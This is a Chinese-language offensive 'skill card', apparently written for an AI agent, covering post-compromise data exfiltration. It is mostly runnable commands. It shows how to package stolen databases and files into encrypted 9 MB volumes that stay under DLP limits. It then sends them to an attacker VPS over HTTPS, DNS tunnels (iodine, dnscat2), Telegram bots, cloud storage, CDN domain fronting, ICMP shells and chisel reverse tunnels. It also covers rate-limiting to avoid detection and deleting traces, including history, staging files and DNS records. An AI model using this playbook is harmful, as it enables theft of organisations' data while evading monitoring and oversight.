---
name: exfil
aliases: ["数据怎么搬出来", "只有53端口能出网", "传出去怕被DLP拦", "传完不知道全不全"]
description: >-
  数据到手要搬出去时用。触发：库/目录已可读、要证明"真拿到了"、通道只有 443 或只有 53、
  不知道该设多少限速、传完不知道有没有截断、DLP 拦 10 MB 以上的包。
  三条通道（HTTPS 自建 / DNS 隧道 / SaaS 白名单）+ 限速公式 + 逐卷校验；落盘行数必须与服务端声称条数一致。
group: postexp
chain_stage: ⑪ 拿权后·外带
absorbed:
  - EXFIL-AND-IMPACT（§一 准备 / §二 通道 / §三 DLP-NDR / §五 证据链 / §六 选通道）
  - narrow-channel-bulk-exfil（分卷与判胜口径）
  - 分卷 · 中转 · DNS 三支
  - offensive-data-exfiltration / data-exfiltration-ops / oob-exfil-kit
version: 1.0.0
---

# 数据外带（搬出去并证明搬完整）

## 一、触发信号

- 已确认可读：`select count(*)` 出数、`ls -l` 出文件、`information_schema` 出体积。
- 通道受限：只有 443 出网、只有 53/udp 出网（`dig @<VPS>` 通而 `nc -z <VPS> 443` 不通）、只放 SaaS 白名单（TG/GitHub/对象存储可达）。
- DLP/NDR 信号：单包 >10 MB 被 reset、`Content-Type` 被改写、上传回 `403` 且响应体含"敏感/审计"字样、上行突增后连接被掐（`curl` 退出码 56 / 18）。
- 数据面：`secure_file_priv` 为空、`--single-transaction` 可跑、导出接口能按 `limit` 回读。

## 二、判据

| 级别 | 判定 | 门槛 |
|---|---|---|
| `exfil-confirmed` | 落盘**行数 == 服务端哨兵声称行数 == 目录/文件 count**，且逐卷 `sha256` 与源一致 | 三者一致 + 哈希一致，缺一不算 |
| `exfil-unverified` | 文件传上去、体积对得上，但没数行数 / 没对哈希 | 只算"通道可用"，不进交付 |
| `exfil-hint` | 通道打通、只传了样本（≤9 MB），或只验证可读没导 | 记带宽与体积，措辞写"通道可用" |
| `false-positive` | 本地中转目录当"已外带"；`total` 计数当落盘行数；快照库当生产全量 | 记分母与排除原因 |

硬门槛：**不信日志，信行数**。落盘后本地逐文件 `wc -l`（或落地库 `COUNT(*)`），与服务端哨兵对得上才算 `exfil-confirmed`。

## 三、命令

### 3.1 先量（不量就选错通道）

```bash
find /data/<DIR> -type f | wc -l; find /data/<DIR> -type f -printf '%s\t%p\n' | sort -rn | head -20; du -sh /data/<DIR>
mysql -h <DBHOST> -u '<USER>' -p'<PASS>' -N -e "select table_schema,table_name,table_rows,round((data_length+index_length)/1048576,1) mb from information_schema.tables where table_schema='<DB>' order by mb desc limit 20;"
head -c 100000000 /tmp/sample.bin | zstd -3 -c | wc -c      # 压缩比抽样，决定分卷数
```

### 3.2 打包：加密 + 分卷 + 逐卷哈希（三通道共用）

```bash
# 首选 7z：AES-256 + 加密文件名 + 9 MB 分卷（压到 DLP 10 MB 阈值下）
7z a -t7z -m0=lzma2 -mx=5 -p'<ARCHPASS>' -mhe=on -v9m /tmp/loot.7z /data/<DIR>
# 无 7z：zstd → openssl 加密 → split
ZSTD_CLEVEL=3 tar --zstd -cf /tmp/loot.tar.zst /data/<DIR>
ARCHPASS='<ARCHPASS>' openssl enc -aes-256-ctr -pbkdf2 -iter 200000 -salt -pass env:ARCHPASS -in /tmp/loot.tar.zst -out /tmp/loot.tar.zst.enc
split -b 9m -d -a 3 /tmp/loot.tar.zst.enc /tmp/loot.part.
sha256sum /tmp/loot.part.* | tee /tmp/loot.sha256           # 逐卷哈希，回传后逐卷比
```

### 3.3 通道一：HTTPS POST 自建端点（1–10 MB/s，最通用）

```bash
# VPS：极简接收端（落盘 + 记来源 IP）
mkdir -p /srv/recv && python3 -c "
from http.server import BaseHTTPRequestHandler, HTTPServer
import os
class H(BaseHTTPRequestHandler):
    def do_POST(self):
        n=int(self.headers.get('Content-Length',0)); open('/srv/recv/'+os.path.basename(self.path),'wb').write(self.rfile.read(n))
        self.send_response(200); self.end_headers(); self.wfile.write(b'ok'); print(self.client_address[0], self.path, n, flush=True)
    def log_message(self,*a): pass
HTTPServer(('0.0.0.0',8443),H).serve_forever()"
# 目标：逐卷上传 + 限速（800 KB/s 压到业务基线以下）+ 逐卷确认
for f in /tmp/loot.part.*; do
  curl -sS -X POST "https://<VPS>/u/$(basename $f)" -H 'Content-Type: application/octet-stream' \
    -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0 Safari/537.36' \
    --data-binary "@$f" --limit-rate 800k --max-time 900 --retry 3 --retry-delay 5 \
    -w '%{http_code} %{size_upload} %{speed_upload}\n' || break
  sleep 3
done
```

### 3.4 通道二：DNS 隧道（只有 53 时，3–80 KB/s）

```bash
# VPS：t1.<DOMAIN> 的 NS 指到本机，再起 iodined
sudo iodined -f -c -P '<DNSPASS>' 10.11.11.1 t1.<DOMAIN>
sudo iodine -f -P '<DNSPASS>' -M 1200 t1.<DOMAIN>          # 目标，本地得 10.11.11.2
for f in /tmp/loot.part.*; do                               # scp 必须限速，否则链路被打爆
  scp -B -l 400 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "$f" root@10.11.11.1:/srv/recv/ || break
  sleep 2
done
# 备选 dnscat2（支持 download 子命令，更稳）：VPS `dnscat2-server t1.<DOMAIN>` / 目标 `./dnscat --dns "domain=t1.<DOMAIN>,server=<VPS>" --secret=<SECRET>`
```

### 3.5 通道三：SaaS 白名单（几乎不被封，走既有凭据）

```bash
# Telegram Bot：单文件 ≤50 MB，按 40 MB 分卷
for f in /tmp/loot.part.*; do
  curl -sS -F "chat_id=<CHAT_ID>" -F "document=@$f" "https://api.telegram.org/bot<TG_TOKEN>/sendDocument" \
    -w '%{http_code} %{size_upload}\n' --limit-rate 1M || break
  sleep 2
done
rclone copy /tmp/loot.part. gd:crypt/<RUN> --bwlimit 2M --transfers 2 --retries 5 --checksum
rclone check /tmp/loot.part. gd:crypt/<RUN> --size-only          # 拿回端逐卷核
aws s3 cp /tmp/loot.part.001 s3://<BUCKET>/<RUN>/ --endpoint-url https://<ENDPOINT> --no-progress
```

### 3.6 限速公式（别凭感觉填）

```text
批大小上限 = 通道单批能力 × 0.8        # 留 TLS/multipart/base64(+33%)/重传余量
分卷数     = ceil(压缩后总字节 / 批大小)
限速       = min(目标出口实测上行 × 0.3, 业务基线 × 0.5)   # 上下行比不要出现 50:1
1 GB 耗时  = 1024 / 速率(MB/s) 秒  →  50 KB/s ≈ 6 h；1 MB/s ≈ 17 min；10 MB/s ≈ 2 min
批数 > 200 说明通道选错，不是分卷没分好
```

### 3.7 外带后校验（不做这步，前面全白干）

```bash
cd /srv/recv && sha256sum -c /tmp/loot.sha256 2>&1 | tee /tmp/verify.log     # 逐卷比哈希
cat /srv/recv/loot.part.* > /tmp/loot.tar.zst.enc                            # 按序重合
ARCHPASS='<ARCHPASS>' openssl enc -d -aes-256-ctr -pbkdf2 -iter 200000 -salt -pass env:ARCHPASS -in /tmp/loot.tar.zst.enc -out /tmp/loot.tar.zst
7z x -p'<ARCHPASS>' /srv/recv/loot.7z.001 -o/srv/data                        # 7z 自动连带后续卷
mysql -h <DBHOST> -u '<USER>' -p'<PASS>' -N -e "select count(*) from <DB>.<TABLE>;" > /tmp/cnt.server
wc -l < /srv/data/<TABLE>.tsv > /tmp/cnt.local
diff <(sort /tmp/cnt.server) <(sort /tmp/cnt.local) && echo COUNT_MATCH      # 三数自洽才算完
```

### 补充：offensive-data-exfiltration 的可执行细节

> 源卡 `hermes-skills/security/offensive-data-exfiltration/SKILL.md`（19708 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**HTTPS Tunneling**

```bash
# Outer SNI = legitimate-site.azureedge.net; inner Host = your collection server
curl -s -H "Host: your-collection.azureedge.net" \
    --data-binary @/tmp/staged.tar.enc https://legitimate-site.azureedge.net/upload

# chisel full tunnel behind CDN
chisel server --port 443 --reverse --auth user:pass  # server side
chisel client --header "Host: your-collection.azureedge.net" \
    https://legitimate-cdn-domain.com R:socks         # client side
```

**ICMP Tunneling**

```bash
# Attacker
sysctl -w net.ipv4.icmp_echo_ignore_all=1
python3 icmpsh_m.py attacker_ip target_ip
```

**Encoding and Encryption**

```bash
base64 -w0 staged.tar.gz | fold -w 60 > /tmp/chunks.txt      # base64 chunks
xxd -p staged.enc > staged.hex                                 # hex for DNS labels
python3 -c "import base64; print(base64.b32encode(open('staged.enc','rb').read()).decode())"
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 样本 + 总数 + 哈希 | 做四项校验（条数/去重/字段/脱敏） | `data-quality-verify` |
| 通道可用但只传了样本 | 按窗口期重算，换更宽通道 | 本卡 §3.6，或 `tunnel-c2` 换通道 |
| 只有 53 通道 + 大数据量 | 只搬 P0 凭据与样本，不搬全量 | 本卡 §3.4，其余记"未导出" |
| DLP 拦包 | 压阈值下 + 改扩展名 + 加密 | 本卡 §3.2；噪声记录归 `anti-forensics` |
| 全量搬完 | 写达成证明（3 样本 + 行数 + 时间 + 主机） | `evidence-index` |
| 外带痕迹要清 | 清暂存目录、撤 NS 记录、删中转账号 | `anti-forensics` |

## 五、常见假阴性（这几条会把"搬到了"判成"没搬到"）

1. **信传输日志不信行数**：`curl` 全 200 但服务端磁盘满 / 被 DLP 截断，体积对不上；必须逐卷 `sha256 -c`。
2. **分卷不按序重合**：`cat loot.part.*` 顺序错一位，解密报 padding error，容易被误判成"口令错了"。
3. **`total` 当落盘行数**：接口 `total=132,405` 但服务端 5 万行处截断；判据是"连续 0 新增即到顶"。
4. **7z 只传第一卷就解**：`7z x loot.7z.001` 会自动找后续卷，缺卷报 `Unexpected end of archive`——那是缺卷，不是文件坏。
5. **base64 通道按原始体积分批**：base64 膨胀 33%，按 8 MB 分批会被 8 MB 上限截断；批大小按 `原始 × 1.37` 反算。
6. **DNS 通道不限速**：全速灌隧道会大量超时重传，看起来像"传输中断"，实际是链路打爆。

## 六、清理与留痕

- 目标侧：删 `/tmp/loot.*`、`/tmp/loot.sha256`、自建暂存表；`unset HISTFILE`。
- VPS 侧：`chmod 700 /srv/recv`；传完 `chattr +i` 或对象存储 `--object-lock-mode COMPLIANCE` 固化。
- 通道侧：停 `iodined`、撤临时 NS 记录、删一次性 TG Bot / webhook / 临时 AK 与中转账号。
- 留痕四件套：**卷清单 + 逐卷 sha256 + 服务端声称条数 + 落地条数**；四个数进交付表，缺一项复核就断。
- 措辞纪律：只抽样写"确认可读，抽样 N 行"；导一表写"导出 <TABLE> 共 N 行（占该库 x%）"；只传 9 MB 写"通道可用，实测 800 KB/s，已回传 9 MB 样本"。**没做的动作一个字都不写。**

## 七、与相邻卡的分工

本卡只负责"把字节搬出去并证明字节完整"；数据对不对、全不全归 `data-quality-verify`，通道怎么建归 `tunnel-c2`。
